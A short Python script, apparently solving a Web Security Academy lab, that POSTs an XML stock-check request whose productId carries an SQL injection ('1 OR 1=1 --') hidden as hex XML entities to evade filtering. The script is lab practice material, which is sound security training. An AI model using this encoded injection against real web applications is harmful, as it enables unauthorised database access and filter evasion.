import requests

url = "https://0a81005b04d0a3cc801e71a20056006d.web-security-academy.net/product/stock"

# Define the XML payload payload
xml_payload = """<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>1 &#x4f;&#x52;&#x20;&#x31;&#x3d;&#x31;&#x20;&#x2d;&#x2d;</productId>
    <storeId>1</storeId>
</stockCheck>
"""

headers = {
    "Content-Type": "application/xml"
}

try:
    response = requests.post(url, data=xml_payload, headers=headers, timeout=10)
    print(f"Status Code: {response.status_code}")
    print("Response text:")
    print(response.text)
except Exception as e:
    print(f"Error occurred: {e}")